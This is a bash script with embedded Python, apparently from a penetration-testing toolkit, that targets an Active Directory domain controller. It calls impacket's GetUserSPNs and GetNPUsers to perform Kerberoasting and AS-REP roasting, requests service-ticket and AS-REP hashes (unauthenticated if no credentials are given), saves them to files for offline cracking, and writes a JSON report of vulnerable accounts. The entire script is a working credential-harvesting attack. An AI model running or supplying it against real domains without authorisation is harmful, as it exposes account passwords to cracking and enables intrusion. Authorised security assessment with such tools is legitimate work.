#!/usr/bin/env bash
set -euo pipefail

# kerberos_check.sh - Kerberos attack surface enumeration
# Usage: kerberos_check.sh <dc_ip> <domain> <output_dir> [username] [password_env_var]
# Checks: Kerberoastable SPNs, AS-REP roastable accounts

usage() {
  cat <<EOF
Usage: $(basename "$0") <dc_ip> <domain> <output_dir> [username] [password_env_var]

Arguments:
  dc_ip           Domain Controller IP
  domain          AD domain name
  output_dir      Directory to write results
  username        Username (optional, tries unauthenticated if omitted)
  password_env_var  Env var name holding password (optional)

Checks: Kerberoastable SPNs, AS-REP roastable users, Kerberos policy.
Tools: impacket (GetUserSPNs, GetNPUsers), kerbrute

Exit codes:
  0  Success
  1  Error
EOF
}

if [[ $# -lt 3 ]]; then
  usage >&2
  exit 1
fi

DC_IP="$1"
DOMAIN="$2"
OUTPUT_DIR="$3"
USERNAME="${4:-}"
PASSWORD_ENV="${5:-}"
PASSWORD=""

if [[ -n "$PASSWORD_ENV" ]]; then
  PASSWORD="${!PASSWORD_ENV:-}"
fi

mkdir -p "$OUTPUT_DIR"
OUTPUT_FILE="${OUTPUT_DIR}/kerberos_check.json"
NOW="$(date -u +"%Y-%m-%dT%H:%M:%SZ")"

echo "[kerberos_check] Checking Kerberos attack surface on ${DC_IP} (${DOMAIN})..." >&2

python3 - "$DC_IP" "$DOMAIN" "$OUTPUT_FILE" "$NOW" "$USERNAME" "$PASSWORD" "$OUTPUT_DIR" <<'PYEOF'
import subprocess
import json
import sys
import os
import re

dc_ip = sys.argv[1]
domain = sys.argv[2]
output_file = sys.argv[3]
scan_time = sys.argv[4]
username = sys.argv[5]
password = sys.argv[6]
output_dir = sys.argv[7]

result = {
    "dc_ip": dc_ip,
    "domain": domain,
    "scan_time": scan_time,
    "kerberoastable_spns": [],
    "asrep_roastable_users": [],
    "findings": []
}

authenticated = bool(username and password)
cred_str = f"{domain}/{username}:{password}" if authenticated else f"{domain}/"

# 1. Kerberoasting - Find SPNs (GetUserSPNs)
try:
    cmd = ["python3", "-m", "impacket.GetUserSPNs", cred_str, "-dc-ip", dc_ip, "-request"]
    if not authenticated:
        cmd.append("-no-pass")
    out = subprocess.run(cmd, capture_output=True, text=True, timeout=30)

    # Parse output for SPN entries
    for line in out.stdout.split("\n"):
        line = line.strip()
        if line and not line.startswith("Impacket") and not line.startswith("ServicePrincipalName") and not line.startswith("-"):
            parts = line.split()
            if len(parts) >= 3:
                result["kerberoastable_spns"].append({
                    "spn": parts[0],
                    "account": parts[1] if len(parts) > 1 else "",
                })

    # Save raw hashes if any
    if "$krb5tgs$" in out.stdout:
        hash_file = os.path.join(output_dir, "kerberoast_hashes.txt")
        hashes = [l for l in out.stdout.split("\n") if "$krb5tgs$" in l]
        with open(hash_file, 'w') as f:
            f.write("\n".join(hashes))
        result["kerberoast_hashes_file"] = hash_file
except Exception as e:
    result.setdefault("errors", []).append(f"GetUserSPNs: {str(e)}")

# 2. AS-REP Roasting - Find accounts without pre-auth (GetNPUsers)
try:
    cmd = ["python3", "-m", "impacket.GetNPUsers", cred_str, "-dc-ip", dc_ip, "-format", "hashcat"]
    if not authenticated:
        cmd.append("-no-pass")
        # Try with a user list if available
        user_list = os.path.join(output_dir, "..", "ad_enum", "users.txt")
        if os.path.isfile(user_list):
            cmd.extend(["-usersfile", user_list])

    out = subprocess.run(cmd, capture_output=True, text=True, timeout=30)

    for line in out.stdout.split("\n"):
        if "$krb5asrep$" in line:
            # Extract username from hash
            match = re.search(r'\$krb5asrep\$23\$(.+?)@', line)
            user = match.group(1) if match else "unknown"
            result["asrep_roastable_users"].append({
                "username": user,
                "hash_available": True
            })

    # Save hashes
    if "$krb5asrep$" in out.stdout:
        hash_file = os.path.join(output_dir, "asrep_hashes.txt")
        hashes = [l for l in out.stdout.split("\n") if "$krb5asrep$" in l]
        with open(hash_file, 'w') as f:
            f.write("\n".join(hashes))
        result["asrep_hashes_file"] = hash_file
except Exception as e:
    result.setdefault("errors", []).append(f"GetNPUsers: {str(e)}")

# Findings
if result["kerberoastable_spns"]:
    result["findings"].append({
        "type": "kerberoastable_accounts",
        "severity": "high",
        "description": f"Found {len(result['kerberoastable_spns'])} Kerberoastable service accounts with SPNs. "
                       "Hashes can be cracked offline to obtain service account passwords.",
        "accounts": [s["account"] for s in result["kerberoastable_spns"]]
    })

if result["asrep_roastable_users"]:
    result["findings"].append({
        "type": "asrep_roastable_accounts",
        "severity": "high",
        "description": f"Found {len(result['asrep_roastable_users'])} accounts with Kerberos pre-authentication disabled. "
                       "AS-REP hashes can be cracked offline.",
        "accounts": [u["username"] for u in result["asrep_roastable_users"]]
    })

with open(output_file, 'w') as f:
    json.dump(result, f, indent=2, ensure_ascii=False)

summary = {
    "status": "ok",
    "kerberoastable": len(result["kerberoastable_spns"]),
    "asrep_roastable": len(result["asrep_roastable_users"])
}
print(json.dumps(summary))
PYEOF

echo "[kerberos_check] Done. Results: ${OUTPUT_FILE}" >&2
